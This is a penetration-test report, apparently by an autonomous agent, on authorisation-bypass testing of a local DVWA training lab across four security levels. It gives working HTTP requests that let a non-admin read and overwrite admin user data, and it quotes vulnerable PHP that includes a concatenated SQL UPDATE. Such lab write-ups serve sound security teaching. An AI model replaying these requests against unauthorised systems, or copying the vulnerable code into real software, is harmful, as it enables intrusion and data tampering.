# Penetration Test Report — DVWA Authorisation Bypass, All Security Levels

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/authorization-bypass/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner-authorized local XAMPP deployment
- Base URL or endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: /dvwa/vulnerabilities/authbypass/
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-directed testing against the owner’s DVWA lab
- Traffic routing: all HTTP requests sent through the Burp proxy from Kali (`http://[REDACTED_INTERNAL_IP]:8080`)
- Evidence method: verbatim HTTP Request/Response snippets and live source-code excerpts from the DVWA tree

## 2. Summary

The authorisation bypass module showed the intended progression clearly. Low relied only on hiding the menu link. Medium protected the page but left the backing data endpoint exposed. High protected the read path but still left the write path available to a non-admin user. Impossible finally enforced the role check on the mutating endpoint too.

Result by level or outcome:
- Low: vulnerable — non-admin can browse directly to the admin-only page
- Medium: vulnerable — non-admin can read privileged user data through the JSON endpoint
- High: vulnerable — non-admin can modify privileged data through the JSON write endpoint
- Impossible: blocked — non-admin write attempt denied

Plain-English summary:
- The core failure is inconsistent server-side authorisation across UI, read API, and write API paths.
- The application improved one layer at a time but kept leaving a forgotten backend path exposed until impossible.

Overall conclusion:
- Hidden menus and partial endpoint hardening are not authorisation controls.
- Every privileged read and write route must enforce role checks independently.

Overall severity / risk:
- Overall: high

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run pre-flight checks
3. Authenticate and set the relevant security level
4. Review the live source code for the exact path under test
5. Exercise normal input behavior
6. Submit exact payloads through the real application flow
7. Capture proof as:
   - verbatim HTTP Request/Response snippets
   - source-code excerpts from the live DVWA files
8. Write findings immediately into findings.md and the report

Shared workflow / setup details:
- Used the non-admin account `gordonb / abc123` for the bypass attempts.
- Used `admin / password` as the verification account where needed.
- Restored the test data after verifying the high-level write bypass.

Representative command pattern:

```bash
curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa.jar "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/authbypass/get_user_data.php"
```

## 4. Cross-level comparison

| Level | Input location | Real weakness | Result |
|---|---|---|---|
| low | direct page browse | menu hiding instead of server-side access control | bypass works |
| medium | JSON read endpoint | page protected, backend data endpoint forgotten | bypass works |
| high | JSON write endpoint | read path fixed, mutating backend path forgotten | bypass works |
| impossible | JSON write endpoint | role check finally applied to write path | bypass blocked |

## 5. Detailed findings by difficulty

### 5.1 LOW — Direct browsing to admin-only page succeeds
HTTP Request
```http
GET /dvwa/vulnerabilities/authbypass/?proof=ablow20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=76rod03g2np7775vfeaivfrf1r; security=low
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<title>Vulnerability: Authorisation Bypass :: Damn Vulnerable Web Application (DVWA)</title>
...
Welcome to the user manager, please enjoy updating your user's details.
```

Why this exchange proves the finding:
- A non-admin session reached and rendered the full admin-only page.

Vulnerable code
```php
if (dvwaCurrentUser() == "admin") {
    $menuBlocks['vulnerabilities'][] = array('id' => 'authbypass', 'name' => 'Authorisation Bypass', 'url' => 'vulnerabilities/authbypass/');
}
```

Why it is vulnerable:
- Hiding a menu entry does not restrict direct access to the route.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\source\low.php`
- `D:\xampp\htdocs\dvwa\dvwa\includes\dvwaPage.inc.php`

Impact
- Any authenticated user can directly reach the privileged interface.

### 5.2 MEDIUM — JSON read endpoint still leaks all user data
HTTP Request
```http
GET /dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=naodqna4e6q87jgsr5av3luaso; security=medium
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
[{"user_id":"1","first_name":"admin","surname":"admin"},{"user_id":"2","first_name":"Gordon","surname":"Brown"}, ...]
```

Why this exchange proves the finding:
- The non-admin session retrieved the full privileged dataset directly from the backend endpoint.

Vulnerable code
```php
if ((dvwaSecurityLevelGet() == "high" || dvwaSecurityLevelGet() == "impossible") && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}

$query  = "SELECT user_id, first_name, last_name FROM users";
```

Why it is vulnerable:
- The page was protected, but the data API only enforced authorisation at higher levels.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\source\medium.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\get_user_data.php`

Impact
- Non-admin users can enumerate privileged records.

### 5.3 HIGH — JSON write endpoint still lets non-admin user modify admin data
HTTP Request
```http
POST /dvwa/vulnerabilities/authbypass/change_user_details.php?proof=abhighpost20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=naodqna4e6q87jgsr5av3luaso; security=high
Content-Type: application/json
Content-Length: 52
Connection: keep-alive

{"id":1,"first_name":"AIPWN","surname":"AuthBypass"}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
{"result":"ok"}
```

Verification request
```http
GET /dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abhighverify20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=l0nptnmvnc8c62l5h4qsb4kimi; security=high
```

Verification response
```http
HTTP/1.1 200 OK
...
[{"user_id":"1","first_name":"AIPWN","surname":"AuthBypass"}, ...]
```

Why these exchanges prove the finding:
- The non-admin write request succeeded and the admin-only readback confirmed the modified data persisted.

Vulnerable code
```php
if (dvwaSecurityLevelGet() == "impossible" && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}
...
$query = "UPDATE users SET first_name = '" . $data->first_name . "', last_name = '" .  $data->surname . "' where user_id = " . $data->id . "";
```

Why it is vulnerable:
- The mutating backend endpoint still trusts any authenticated caller at high.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\source\high.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\change_user_details.php`

Impact
- Non-admin users can tamper with privileged records.

### 5.4 IMPOSSIBLE — Non-admin write attempt is denied
HTTP Request
```http
POST /dvwa/vulnerabilities/authbypass/change_user_details.php?proof=abimp20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=4lhps74rqimu5uug2gpmui3jfs; security=impossible
Content-Type: application/json
Content-Length: 47
Connection: keep-alive

{"id":1,"first_name":"NOPE","surname":"Denied"}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
{"result":"fail","error":"Access denied"}
```

Why this exchange proves the remediation:
- The same write-path technique that worked at high was rejected once the role check was applied.

Relevant code (defensive path)
```php
if (dvwaSecurityLevelGet() == "impossible" && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}
```

Why it is not vulnerable:
- The write endpoint now enforces the user role before making the update.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\change_user_details.php`

Impact
- The tested non-admin modification path fails.

## 6. Objective / outcome

- Objective: determine whether a non-admin user can access or manipulate admin-only functionality at each level.
- Outcome:
  - low bypassed
  - medium bypassed
  - high bypassed
  - impossible blocked

## 7. Remediation

### Priority 1 — enforce authorisation on every privileged route and endpoint
Apply role checks to the page, the read API, and the write API consistently.

### Priority 2 — deny by default
Backend routes should reject non-authorized callers unless explicitly allowed.

### Priority 3 — validate per-record permissions on write paths
Do not assume that protecting the UI or read path also protects mutating operations.

## 8. Evidence index

- [low/findings.md](low/findings.md)
- [medium/findings.md](medium/findings.md)
- [high/findings.md](high/findings.md)
- [impossible/findings.md](impossible/findings.md)

## 9. Conclusion

The authorisation bypass lab demonstrates a classic real-world pattern: developers fix the obvious interface path first, then progressively discover forgotten backend routes. Low, medium, and high all remain broken for different reasons, and only impossible enforces authorisation consistently across the tested paths.
